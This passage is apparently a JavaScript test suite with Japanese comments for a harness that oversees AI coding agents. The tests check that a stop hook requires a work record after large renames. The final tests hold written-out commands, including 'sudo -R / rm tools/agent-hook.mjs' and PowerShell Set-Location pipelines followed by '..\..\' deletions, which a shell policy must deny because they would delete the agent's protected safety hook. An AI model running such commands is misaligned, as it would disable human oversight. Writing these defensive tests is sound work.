  assert.equal(result.status, 0, result.stderr);
  return result.stdout;
}
async function gitInit(directory) {
  git(directory, 'init', '-q');
  for (const [key, value] of [['user.name', 'harness-test'], ['user.email', 'harness-test@example.invalid'], ['commit.gpgsign', 'false'], ['core.autocrlf', 'false']]) git(directory, 'config', key, value);
  git(directory, 'add', '-A');
  git(directory, 'commit', '-q', '-m', 'init');
}
const modules = count => Array.from({ length: count }, (_, index) => `src/legacy/mod${String(index + 1).padStart(2, '0')}.py`);
const moved = name => name.replace('src/legacy/', 'src/modern/');
// 案件のフォルダーをGitのトップにし、src/legacy/ に count 個のファイルを置いて commit する（nested なら親のフォルダーをリポジトリにする）。
async function gitFixture(t, { files = 31, nested = false } = {}) {
  const root = await fixture(t, { nested });
  for (const name of modules(files)) await put(root, name, `# ${name}\n`);
  await gitInit(nested ? dirname(root) : root);
  return root;
}
const wait = ms => new Promise(done => setTimeout(done, ms));
// 会話と同じ順で、シェルのツールとしてhookを通してから、実際に改名・移動する。
const RENAME_CODE = "const fs=require('fs');fs.mkdirSync('src/modern',{recursive:true});for(const f of fs.readdirSync('src/legacy'))fs.renameSync('src/legacy/'+f,'src/modern/'+f)";
async function moveModules(root, provider, method, env = process.env) {
  const command = { 'git mv': 'git mv src/legacy src/modern', mv: 'mv src/legacy src/modern', node: `node -e "${RENAME_CODE}"` }[method];
  assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command), env)), false, command);
  if (method === 'git mv') git(root, 'mv', 'src/legacy', 'src/modern');
  else if (method === 'node') assert.equal(spawnSync(process.execPath, ['-e', RENAME_CODE], { cwd: root, encoding: 'utf8' }).status, 0);
  else if (spawnSync('mv', ['src/legacy', 'src/modern'], { cwd: root, encoding: 'utf8' }).status !== 0) await rename(join(root, 'src/legacy'), join(root, 'src/modern'));
}
// 指定したファイルを1件ずつ git mv する（hookを1回通してから）。
async function gitMoveEach(root, provider, names) {
  const command = names.map(name => `git mv ${name} ${moved(name)}`).join(' && ');
  assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
  await mkdir(join(root, 'src/modern'), { recursive: true });
  for (const name of names) git(root, 'mv', name, moved(name));
}

for (const provider of ['claude', 'copilot']) {
  for (const method of ['git mv', 'mv', 'node']) {
    test(`${provider}: シェルで31ファイルを改名・移動すると（${method}）、終了時に31件として記録を求める（開いている作業記録が無いので log を案内する）`, needsGit, async t => {
      const root = await gitFixture(t);
      await moveModules(root, provider, method);
      const started = Date.now();
      const blocked = hook(root, provider, 'stop');
      t.diagnostic(`stop hook: ${Date.now() - started}ms`);
      assert.equal(blocked.decision, 'block');
      assert.match(blocked.reason, /（31件: /);
      assert.match(blocked.reason, /src\/modern\/mod01\.py/);
      assert.match(blocked.reason, /3件を超える変更（シェルでの改名・移動・一括置換を含む）のため、終了前に作業メモを残してください/);
      // 開いている作業記録が無いので作業ログ（log）を案内し、作業記録を作らせない（build の作業記録は人の承認待ちのまま残るため）。
      assert.match(blocked.reason, /node tools\/harness\.mjs log --summary "[^"]+" --file /);
      assert.doesNotMatch(blocked.reason, /session start/);
      assert.doesNotMatch(blocked.reason, /--intent/);
      assert.match(blocked.reason, /利用者にコマンドの実行を頼まないでください/);
    });
  }

  test(`${provider}: 開いている作業記録がある時、3件を超える変更は log では解除せず、その作業記録の checkpoint の後は求めない`, needsGit, async t => {
    const root = await gitFixture(t);
    await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
    await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
    await put(root, 'work/sessions/S-1.md', sessionRecord('S-1'));
    await moveModules(root, provider, 'git mv');
    const first = hook(root, provider, 'stop');
    assert.equal(first.decision, 'block');
    assert.match(first.reason, /（31件: /);
    await wait(20);
    recordCommand(root, provider, ['log', '--summary', 'モジュールを src/modern へ移動した', '--file', 'src/modern/mod01.py']);
    const blocked = hook(root, provider, 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /（31件: /);
    assert.match(blocked.reason, /作業記録（session）/);
    assert.match(blocked.reason, /作業ログ（log）では済みません/);
    // 開いている作業記録があれば、そのIDで checkpoint を案内する。作業ログや作業記録の作成は案内しない。
    assert.match(blocked.reason, /開いている作業記録（S-1）に記録する: node tools\/harness\.mjs session checkpoint --id S-1 /);
    assert.doesNotMatch(blocked.reason, /harness\.mjs log --summary/);
    assert.doesNotMatch(blocked.reason, /session start/);
    assert.doesNotMatch(blocked.reason, /--intent/);
    assert.match(blocked.reason, /利用者にコマンドの実行を頼まないでください/);
    await wait(20);
    recordCommand(root, provider, ['session', 'checkpoint', '--id', 'S-1', '--summary', 'モジュールを src/modern へ移動し、テストで確認', '--next', 'none']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
    const lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.doesNotMatch(lines[0], /作業メモ未記録/);
  });

  test(`${provider}: 開いている作業記録が無い時は、3件を超える変更も log で解除する（閉じた作業記録は開いているとみなさない）`, needsGit, async t => {
    const root = await gitFixture(t);
    await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
    await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
    await put(root, 'work/sessions/S-0.md', sessionRecord('S-0').replace('status: active', 'status: blocked'));
    await moveModules(root, provider, 'node');
    const blocked = hook(root, provider, 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /（31件: /);
    assert.match(blocked.reason, /3件を超える変更（シェルでの改名・移動・一括置換を含む）のため、終了前に作業メモを残してください/);
    assert.match(blocked.reason, /node tools\/harness\.mjs log --summary "[^"]+" --file /);
    assert.doesNotMatch(blocked.reason, /session start/);
    assert.doesNotMatch(blocked.reason, /--intent/);
    assert.doesNotMatch(blocked.reason, /S-0/);
    assert.match(blocked.reason, /利用者にコマンドの実行を頼まないでください/);
    await wait(20);
    recordCommand(root, provider, ['log', '--summary', 'モジュールを src/modern へ移動した', '--file', 'src/modern/mod01.py']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
    const lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /モジュールを src\/modern へ移動した/);
    assert.doesNotMatch(lines[0], /作業メモ未記録/);
    assert.equal((await readdir(join(root, 'work/sessions'))).filter(name => name.endsWith('.md')).length, 1);
  });

  test(`${provider}: 開いている作業記録が無い時でも session start の後は求めない（作業記録の操作は常に解除する）。注意が必要な箇所だけ（3件以下）は従来どおり log で解除する`, needsGit, async t => {
    const root = await gitFixture(t);
    await put(root, 'databricks.yml', 'bundle: {}\n');
    git(root, 'add', 'databricks.yml');
    git(root, 'commit', '-q', '-m', 'bundle');
    await moveModules(root, provider, 'node');
    const blocked31 = hook(root, provider, 'stop');
    assert.equal(blocked31.decision, 'block');
    assert.doesNotMatch(blocked31.reason, /session start/);
    await wait(20);
    // intent に依らず作業記録の操作として解除する（ここでは人の承認待ちにならない investigate で作る）。
    recordCommand(root, provider, ['session', 'start', '--title', 'モジュールの移動', '--intent', 'investigate', '--objective', 'src/modern へ移す']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
    // 次の応答: シェルで databricks.yml だけを書き換える（注意が必要な箇所、1件）。作業記録は開いているが、3件以下なので log で解除する。
    assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, 'sed -i s/{}/{name: demo}/ databricks.yml'))), false);
    await put(root, 'databricks.yml', 'bundle: {name: demo}\n');
    const blocked = hook(root, provider, 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /（1件: databricks\.yml）/);
    assert.match(blocked.reason, /作業メモ/);
    assert.match(blocked.reason, /node tools\/harness\.mjs log --summary/);
    await wait(20);
    recordCommand(root, provider, ['log', '--summary', 'bundle の名前を追加した', '--file', 'databricks.yml']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
  });

  test(`${provider}: 2回目の停止では止めず、改名したファイルを含めて「作業メモ未記録」と自動記録する`, needsGit, async t => {
    const root = await gitFixture(t);
    await moveModules(root, provider, 'mv');
    assert.equal(hook(root, provider, 'stop').decision, 'block');
    assert.deepEqual(hook(root, provider, 'stop', { stop_hook_active: true }), {});
    const lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /作業メモ未記録/);
    assert.match(lines[0], /src\/modern\/mod01\.py/);
    // 記録した後は、同じ変更で再び止めたり重複して記録したりしない。
    assert.deepEqual(hook(root, provider, 'stop'), {});
    assert.equal((await logLines(root)).length, 1);
  });

  test(`${provider}: 編集ツールで2件・git mv で1件の改名は止めずに自動記録し、改名は1件と数える（3件では止めず4件で止める）`, needsGit, async t => {
    const root = await gitFixture(t, { files: 9 });
    const names = modules(9);
    await edit(root, provider, names[0]);
    await edit(root, provider, 'src/app/new.py', 'x');
    assert.deepEqual(hook(root, provider, 'stop'), {});
    let lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /自動記録/);
    assert.match(lines[0], /src\/legacy\/mod01\.py/);
    assert.match(lines[0], /src\/app\/new\.py/);
    // 次の応答: 1件の改名（前の応答の変更は数えない）。
    await gitMoveEach(root, provider, [names[1]]);
    assert.deepEqual(hook(root, provider, 'stop'), {});
    lines = await logLines(root);
    assert.equal(lines.length, 2);
    assert.match(lines[1], /src\/modern\/mod02\.py/);
    assert.match(lines[1], /src\/legacy\/mod02\.py/);
    assert.doesNotMatch(lines[1], /mod01|new\.py/);
    // 3件の改名は止めない。
    await gitMoveEach(root, provider, names.slice(2, 5));
    assert.deepEqual(hook(root, provider, 'stop'), {});
    assert.equal((await logLines(root)).length, 3);
    // 4件の改名は止める。
    await gitMoveEach(root, provider, names.slice(5, 9));
    const blocked = hook(root, provider, 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /（4件: /);
  });
}

test('応答の前からの変更・文書・記録・ハーネスが管理する場所は数えず、応答の中で改名して commit したものは数える', needsGit, async t => {
  const root = await gitFixture(t, { files: 14 });
  const names = modules(14);
  // 応答の前から10件が変わっている。
  for (const name of names.slice(0, 10)) await put(root, name, `# ${name} changed before\n`);
  await edit(root, 'claude', 'src/app/a.py');
  await edit(root, 'claude', 'src/app/b.py');
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  let lines = await logLines(root);
  assert.equal(lines.length, 1);
  assert.match(lines[0], /src\/app\/a\.py/);
  assert.doesNotMatch(lines[0], /mod0/);
  // 次の応答: 前からの10件を commit するだけなら数えない。
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git add src/legacy && git commit -m "前からの変更"'))), false);
  git(root, 'add', 'src/legacy');
  git(root, 'commit', '-q', '-m', 'before');
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.equal((await logLines(root)).length, 1);
  // 次の応答: 文書・記録・ハーネスが管理する場所（ハーネスの更新や記録のコマンドで変わる）は数えない。
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git status --short'))), false);
  for (const name of ['docs/product/notes.md', 'work/notes/a.md', 'work/plans/b.md', 'work/evidence/c.json', '.harness/state.json', '.claude/skills/x/SKILL.md', '.github/copilot-instructions.md', 'harness/extra.json', 'tools/lib/extra.mjs', 'AGENTS.md', 'CLAUDE.md']) await put(root, name, 'x');
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.equal((await logLines(root)).length, 1);
  // 次の応答: 4件を改名して commit すると、作業ツリーに差分が無くても数える。
  await gitMoveEach(root, 'claude', names.slice(10, 14));
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git commit -m "移動"'))), false);
  git(root, 'commit', '-q', '-m', 'move');
  assert.equal(git(root, 'status', '--porcelain', '--untracked-files=no').trim(), '');
  const blocked = hook(root, 'claude', 'stop');
  assert.equal(blocked.decision, 'block');
  assert.match(blocked.reason, /（4件: /);
  assert.match(blocked.reason, /src\/modern\/mod11\.py/);
});

test('作業記録の操作の後にシェルで改名・削除したものは、改めて数える', needsGit, async t => {
  const root = await gitFixture(t, { files: 9 });
  const names = modules(9);
  await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
  await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
  await put(root, 'work/sessions/S-1.md', sessionRecord('S-1'));
  // 先に記録してから、4件を改名する。
  recordCommand(root, 'claude', ['session', 'checkpoint', '--id', 'S-1', '--summary', '移動の前の状態を記録', '--next', '移動する']);
  await wait(50);
  await gitMoveEach(root, 'claude', names.slice(0, 4));
  assert.match(hook(root, 'claude', 'stop').reason ?? '', /（4件: /);
  await wait(50);
  recordCommand(root, 'claude', ['session', 'checkpoint', '--id', 'S-1', '--summary', '4件を移動した', '--next', '残りを消す']);
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  // 次の応答: 先に記録してから、4件を削除する（消えたファイルは親のフォルダーの時刻で比べる）。
  recordCommand(root, 'claude', ['session', 'checkpoint', '--id', 'S-1', '--summary', '削除の前の状態を記録', '--next', '削除する']);
  await wait(50);
  const command = `git rm -q ${names.slice(4, 8).join(' ')}`;
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), false, command);
  git(root, 'rm', '-q', ...names.slice(4, 8));
  const blocked = hook(root, 'claude', 'stop');
  assert.equal(blocked.decision, 'block');
  assert.match(blocked.reason, /（4件: src\/legacy\/mod05\.py/);
});

test('Gitのリポジトリでない案件・親のリポジトリの中の案件・Gitが無い時は、編集ツールの記録だけで数える', needsGit, async t => {
  // Gitのリポジトリでない案件: シェルでの改名は数えない（従来の動き）。
  const plain = await fixture(t);
  for (const name of modules(31)) await put(plain, name, `# ${name}\n`);
  await moveModules(plain, 'claude', 'node');
  assert.deepEqual(hook(plain, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(plain), []);
  // 親のリポジトリの中で、自分の .git を持たない案件: 親の差分を拾わない。
  const nested = await gitFixture(t, { nested: true });
  await moveModules(nested, 'claude', 'git mv');
  assert.deepEqual(hook(nested, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(nested), []);
  for (const name of ['a', 'b', 'c', 'd']) await edit(nested, 'claude', `apps/sales/src/${name}.tsx`);
  const nestedBlocked = hook(nested, 'claude', 'stop');
  assert.equal(nestedBlocked.decision, 'block');
  assert.match(nestedBlocked.reason, /（4件: apps\/sales\/src\/a\.tsx/);
  // Gitが無い時（PATHから外す）: 改名は数えず、編集ツールの記録だけで判定する。
  const noGit = Object.fromEntries(Object.entries(process.env).filter(([key]) => key.toUpperCase() !== 'PATH'));
  noGit.PATH = join(plain, 'no-git-here');
  const missing = await gitFixture(t);
  await moveModules(missing, 'copilot', 'node', noGit);
  assert.deepEqual(hook(missing, 'copilot', 'stop', {}, noGit), {});
  assert.deepEqual(await logLines(missing), []);
  for (const name of ['a', 'b', 'c', 'd']) await edit(missing, 'copilot', `apps/sales/src/${name}.tsx`, 'changed', noGit);
  assert.equal(hook(missing, 'copilot', 'stop', {}, noGit).decision, 'block');
});

test('31件の改名の終了時の確認は2秒未満で終わる', needsGit, async t => {
  const root = await gitFixture(t);
  await moveModules(root, 'claude', 'git mv');
  const started = performance.now();
  const reason = await stopRecordCheck(root, { session_id: 'host-1' });
  const elapsed = performance.now() - started;
  t.diagnostic(`stopRecordCheck: ${Math.round(elapsed)}ms`);
  assert.match(reason, /（31件: /);
  assert.ok(elapsed < 2000, `${elapsed}ms`);
});

// ---- まとめ直した commit・上流の古い commit・ハーネスが管理する場所・Gitの環境変数 ----
// 上流から取り込む古い commit は、committer date を過去にして作る（応答の基準の時刻より前）。
const PAST = '2020-01-02T03:04:05Z';
function gitPast(root, ...args) {
  const result = spawnSync('git', ['-C', root, ...args], { encoding: 'utf8', env: { ...gitEnv(), GIT_COMMITTER_DATE: PAST, GIT_AUTHOR_DATE: PAST } });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout;
}
async function tempRepository(t) {
  const base = await realpath(tmpdir()), directory = await mkdtemp(join(base, 'harness-edit-records-0'));
  t.after(async () => {
    assert.ok(directory.startsWith(base + sep));
    await rm(directory, { recursive: true, force: true });
  });
  return directory;
}
const trackedClean = root => git(root, 'status', '--porcelain', '--untracked-files=no').trim() === '';

for (const way of ['amend', 'squash']) {
  test(`claude: 改名を${way === 'amend' ? ' commit --amend' : ' reset --soft と commit'}でまとめ直しても、作業ツリーに差分が無くても31件として記録を求める`, needsGit, async t => {
    const root = await gitFixture(t);
    await put(root, 'src/app/main.py', 'print(1)\n');
    git(root, 'add', 'src/app/main.py');
    git(root, 'commit', '-q', '-m', 'second');
    const command = way === 'amend' ? 'git mv src/legacy src/modern && git commit --amend --no-edit' : 'git mv src/legacy src/modern && git reset --soft HEAD~1 && git commit -m squash';
    assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), false, command);
    git(root, 'mv', 'src/legacy', 'src/modern');
    if (way === 'amend') git(root, 'commit', '-q', '--amend', '--no-edit');
    else { git(root, 'reset', '-q', '--soft', 'HEAD~1'); git(root, 'commit', '-q', '-m', 'squash'); }
    assert.ok(trackedClean(root));
    const blocked = hook(root, 'claude', 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /（31件: /);
    assert.match(blocked.reason, /src\/modern\/mod01\.py/);
    // まとめ直す前からあった commit の変更（src/app/main.py）は数えない。
    assert.doesNotMatch(blocked.reason, /src\/app\/main\.py/);
  });
}

test('claude: メッセージだけの amend、fast-forward の pull で上流の古い commit を取り込んだだけ、ブランチの切替だけは数えない', needsGit, async t => {
  const root = await gitFixture(t);
  await put(root, 'src/app/main.py', 'print(1)\n');
  git(root, 'add', 'src/app/main.py');
  git(root, 'commit', '-q', '-m', 'second');
  // メッセージだけを変える amend: 木の差分が空なので数えない。
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git commit --amend -m "文言を直した"'))), false);
  git(root, 'commit', '-q', '--amend', '-m', 'second (reworded)');
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(root), []);
  // 上流（別の clone）で過去の日付の commit が5ファイルを足し、案件では fast-forward の pull で取り込むだけ。
  const upstream = await tempRepository(t);
  git(upstream, 'clone', '-q', root, '.');
  for (const [key, value] of [['user.name', 'harness-test'], ['user.email', 'harness-test@example.invalid'], ['commit.gpgsign', 'false'], ['core.autocrlf', 'false']]) git(upstream, 'config', key, value);
  for (let index = 1; index <= 5; index += 1) await put(upstream, `src/shared/u${index}.py`, `# upstream ${index}\n`);
  git(upstream, 'add', 'src/shared');
  gitPast(upstream, 'commit', '-q', '-m', 'upstream');
  const before = git(root, 'rev-parse', 'HEAD').trim();
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git pull --ff-only'))), false);
  git(root, 'pull', '-q', '--ff-only', upstream, 'HEAD');
  assert.notEqual(git(root, 'rev-parse', 'HEAD').trim(), before);
  assert.equal(git(root, 'merge-base', '--is-ancestor', before, 'HEAD'), '');
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(root), []);
  // ブランチの切替だけ（今のHEADの祖先でない、過去の日付の commit が5ファイルを変えたブランチへ）。
  git(root, 'switch', '-q', '-c', 'feature', 'HEAD~1');
  for (const name of modules(5)) await put(root, name, `# ${name} on feature\n`);
  git(root, 'add', 'src/legacy');
  gitPast(root, 'commit', '-q', '-m', 'feature');
  git(root, 'switch', '-q', '-');
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'git switch feature'))), false);
  git(root, 'switch', '-q', 'feature');
  assert.ok(trackedClean(root));
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(root), []);
});

// 配布の管理一覧（tools/lib/distribution.mjs の管理対象）に入るハーネスのファイル。保護対象（PROTECTED）には入らない。
const MANAGED = ['.gitattributes', 'ARCHITECTURE.md', 'scripts/setup.sh', 'tests/edit-records.test.mjs', 'tests/hooks.test.mjs', 'vendor/databricks-skills/databricks-apps/SKILL.md'];
test('配布の管理一覧に入るハーネスのファイルは、ハーネスの更新の応答でシェルで書き換えても数えず、製品のファイルは数える', needsGit, async t => {
  const root = await fixture(t);
  for (const name of [...MANAGED, ...modules(4)]) await put(root, name, `# ${name}\n`);
  await gitInit(root);
  const update = 'node tools/update-harness.mjs apply --source ../databricks-dev-harness --target .';
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', update))), false, update);
  for (const name of MANAGED) await put(root, name, `# ${name} updated\n`);
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(root), []);
  // 次の応答: 製品のファイル（src/ の4件）は数える。ハーネスのファイルは件数にも一覧にも入れない。
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'sed -i s/#/##/ src/legacy/mod01.py'))), false);
  for (const name of [...modules(4), ...MANAGED]) await put(root, name, `## ${name} changed again\n`);
  const blocked = hook(root, 'claude', 'stop');
  assert.equal(blocked.decision, 'block');
  assert.match(blocked.reason, /（4件: src\/legacy\/mod01\.py/);
  for (const name of MANAGED) assert.ok(!blocked.reason.includes(name), name);
});

test('外から渡された GIT_DIR・GIT_WORK_TREE・GIT_INDEX_FILE を使わず、基準と終了時の確認で案件の .git/index を書き換えない', needsGit, async t => {
  const root = await gitFixture(t);
  // 別のリポジトリを指す環境変数を hook に渡しても、案件のGitで31件を数える。
  const decoy = await tempRepository(t);
  await put(decoy, 'decoy.txt', 'decoy\n');
  await gitInit(decoy);
  const outsideGit = { ...process.env, GIT_DIR: join(decoy, '.git'), GIT_WORK_TREE: decoy, GIT_INDEX_FILE: join(decoy, '.git', 'index') };
  await moveModules(root, 'claude', 'git mv', outsideGit);
  const blocked = hook(root, 'claude', 'stop', {}, outsideGit);
  assert.equal(blocked.decision, 'block');
  assert.match(blocked.reason, /（31件: /);
  assert.deepEqual(hook(root, 'claude', 'stop', { stop_hook_active: true }, outsideGit), {});
  git(root, 'commit', '-q', '-m', 'move');
  // 中身を変えずに更新時刻だけを変え（index の stat 情報が古くなる）、次の応答で4件を書き換える。
  // ふつうの git status は index を書き直すが、hook は --no-optional-locks で読むだけにする。
  await wait(1100);
  const later = new Date(Date.now() + 60000);
  for (const name of modules(31).map(moved)) await utimes(join(root, name), later, later);
  const indexBefore = await readFile(join(root, '.git/index'));
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'sed -i s/#/##/ src/modern/mod01.py'), outsideGit)), false);
  for (const name of modules(4).map(moved)) await put(root, name, `## ${name}\n`);
  const second = hook(root, 'claude', 'stop', {}, outsideGit);
  assert.equal(second.decision, 'block');
  assert.match(second.reason, /（4件: /);
  assert.deepEqual(await readFile(join(root, '.git/index')), indexBefore);
});

// ---- 案件のGitの設定（署名の表示）と、committer date が古い commit を上に載せた時 ----
// 署名の鍵とグローバル設定は一時ディレクトリに作り、利用者の鍵（~/.ssh）やグローバル設定を使わない・書き換えない。
function gitWith(env, root, ...args) {
  const result = spawnSync('git', ['-C', root, ...args], { encoding: 'utf8', env });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout;
}
test('claude: 署名付き commit と log.showSignature=true の案件でも、応答の中で31件を改名して commit したものを数える', needsGit, async t => {
  const keys = await tempRepository(t);
  const globalConfig = join(keys, 'gitconfig');
  await writeFile(globalConfig, '');
  const env = { ...gitEnv(), GIT_CONFIG_GLOBAL: globalConfig };
  const key = join(keys, 'signing_ed25519');
  const made = spawnSync('ssh-keygen', ['-q', '-t', 'ed25519', '-N', '', '-C', 'harness-test', '-f', key], { encoding: 'utf8', env });
  if (made.error?.code === 'ENOENT') {
    t.skip('ssh-keygen が無いため、署名付き commit を作れない');
    return;
  }
  assert.equal(made.status, 0, made.stderr);
  const root = await fixture(t);
  for (const name of modules(31)) await put(root, name, `# ${name}\n`);
  const run = (...args) => gitWith(env, root, ...args);
  run('init', '-q');
  for (const [name, value] of [['user.name', 'harness-test'], ['user.email', 'harness-test@example.invalid'], ['core.autocrlf', 'false'], ['gpg.format', 'ssh'], ['user.signingkey', key], ['commit.gpgsign', 'true'], ['log.showSignature', 'true']]) run('config', name, value);
  run('add', '-A');
  run('commit', '-q', '-m', 'init');
  // 設定どおりなら git log の見出しの前に署名の確認の文が付く（この試験が後退の条件を再現していることの確かめ）。
  assert.match(run('cat-file', 'commit', 'HEAD'), /^gpgsig /m);
  assert.doesNotMatch(run('log', '-1', '--format=%x01%ct'), /^\x01/);
  const command = 'git mv src/legacy src/modern && git commit -m mv';
  assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command), env)), false, command);
  run('mv', 'src/legacy', 'src/modern');
  run('commit', '-q', '-m', 'mv');
  assert.match(run('cat-file', 'commit', 'HEAD'), /^gpgsig /m);
  assert.equal(run('status', '--porcelain', '--untracked-files=no').trim(), '');
  const blocked = hook(root, 'claude', 'stop', {}, env);
  assert.equal(blocked.decision, 'block');
  assert.match(blocked.reason, /（31件: /);
  assert.match(blocked.reason, /src\/modern\/mod01\.py/);
});

for (const way of ['commit', 'amend']) {
  test(`claude: 改名の${way === 'amend' ? ' commit --amend' : ' commit'}の上に committer date が古い commit を載せても、31件以上として記録を求める`, needsGit, async t => {
    const root = await gitFixture(t);
    if (way === 'amend') {
      await put(root, 'src/app/main.py', 'print(1)\n');
      git(root, 'add', 'src/app/main.py');
      git(root, 'commit', '-q', '-m', 'second');
    }
    const command = `git mv src/legacy src/modern && git commit ${way === 'amend' ? '--amend --no-edit' : '-m mv'} && git commit -m old`;
    assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), false, command);
    git(root, 'mv', 'src/legacy', 'src/modern');
    if (way === 'amend') git(root, 'commit', '-q', '--amend', '--no-edit');
    else git(root, 'commit', '-q', '-m', 'mv');
    // 上に載せる commit は committer date を過去にする（git log --since はここで辿りを止める）。
    await put(root, 'src/app/old.py', 'print(0)\n');
    git(root, 'add', 'src/app/old.py');
    gitPast(root, 'commit', '-q', '-m', 'old date');
    assert.ok(trackedClean(root));
    const blocked = hook(root, 'claude', 'stop');
    assert.equal(blocked.decision, 'block');
    const count = Number(blocked.reason.match(/（(\d+)件: /)?.[1]);
    assert.ok(count >= 31, blocked.reason);
    assert.match(blocked.reason, /src\/modern\/mod01\.py/);
  });
}

// sudo -R / の / をプログラムと読むとコマンドが消え、nsenter -r は次の語を値として読み飛ばしすぎて、保護ファイルの削除が抜けていた。
test('案件の根で sudo -R・--chroot・nsenter -r の後ろの保護ファイルの削除・書込みを止める', async t => {
  const root = await fixture(t);
  for (const command of ['sudo -R / rm tools/agent-hook.mjs', 'sudo --chroot / tee tools/agent-hook.mjs', 'nsenter -t 1 -r rm tools/agent-hook.mjs',
    'sudo -R /mnt/ rm tools/agent-hook.mjs', 'nsenter -t 1 -w rm tools/agent-hook.mjs', 'sudo --unknown / rm tools/agent-hook.mjs']) {
    assert.match(await productShellDenial(root, command, {}, 'bash') ?? '', /シェルからも/, command);
  }
  // 止めすぎない: 製品のファイルの削除は通す。
  for (const command of ['sudo -R / rm apps/old.txt', 'nsenter -t 1 -r rm apps/old.txt']) assert.equal(await productShellDenial(root, command, {}, 'bash'), null, command);
});

// PowerShell ではパイプの入力が Set-Location の -Path・-LiteralPath に束縛されて場所が動く（'apps/x' | Set-Location、Get-Item apps/x | Set-Location、
// mkdir z | Set-Location。複数来る時は順に移る）。判定は引数だけを読んでいたので、移った場所からの .. を含む書込み・削除を通していた。
test('パイプの入力で移る Set-Location の後の、移った場所からの安全装置の削除を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async command => assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', /シェルからも/, `powershell: ${command}`);
  const up2 = 'Remove-Item ..\\..\\tools\\agent-hook.mjs', up1 = 'Remove-Item ..\\tools\\agent-hook.mjs';
  for (const command of [
    `'apps/x' | Set-Location; ${up2}`,
    `Get-Item apps/x | Set-Location; ${up2}`,
    `Get-ChildItem -Directory apps | Set-Location; ${up2}`,
    `mkdir z | Set-Location; ${up1}`,
    `New-Item -ItemType Directory z | Set-Location; ${up1}`,
    `'apps/x' | Push-Location; ${up2}`,
    `'apps/x' | cd; ${up2}`,
    `'apps/x' | sl; ${up2}`,
    `'apps/x' | chdir; ${up2}`,
    `'apps/x' | Set-Location -PassThru; ${up2}`,
    `'apps/x','apps' | Set-Location; ${up2}`,
    `'apps/x','apps' | Set-Location; ${up1}`,
    "'apps/x' | Set-Location; Remove-Item ..\\..\\harness\\router.json",
    "'apps\\x' | Set-Location; Remove-Item ..\\..\\harness\\router.json",
    `"apps/x" | Set-Location; ${up2}`,
    `Resolve-Path apps/x | Set-Location; ${up2}`,
    `ni -Path apps -Name z -ItemType Directory | Set-Location; ${up2}`,
  ]) await deny(command);
});

test('パイプの入力で移った場所からの製品のファイルの削除と、bash・cmd のパイプの後ろの cd は止めない', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  for (const command of ["'apps/x' | Set-Location; Remove-Item apps/x/old.txt", "'apps/x' | Set-Location; Remove-Item old.txt", 'Get-Item apps/x | Set-Location; Remove-Item old.txt']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, `powershell: ${command}`);
  }
  // bash・cmd の cd はパイプの入力を読まない（場所は動かない）。
  assert.equal(await productShellDenial(root, 'echo apps/x | cd; rm ../../tools/agent-hook.mjs', { cwd: root }, 'bash'), null);
  assert.equal(await productShellDenial(root, 'echo apps\\x | cd & del old.txt', { cwd: root }, 'cmd'), null);
});

test('パイプの入力で移る Set-Location を 300 段並べても 2 秒未満で返り、後ろの安全装置の削除を止める', async t => {
  const root = await fixture(t);
  // 段ごとに移った場所と元の場所の和で候補が倍に増え、上限（32）を超えるので、後ろの相対パスの書込みは場所の候補が多すぎるとして止める。
